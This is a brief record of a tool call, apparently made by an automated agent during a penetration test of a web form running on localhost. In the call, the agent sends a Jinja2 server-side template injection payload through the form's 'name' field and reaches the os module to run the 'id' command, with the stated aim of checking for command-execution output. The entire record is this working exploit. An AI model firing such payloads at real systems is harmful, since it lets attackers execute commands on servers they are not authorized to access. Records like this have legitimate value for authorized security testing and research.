# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check response for uid= output or error traceback","directly_call_identifier":"jinja2_rce_id_payload_post","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}\u0026email=test@test.com\u0026phone=1234567890\u0026experience=5\u0026license=DL123","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32868/submit"}}
```

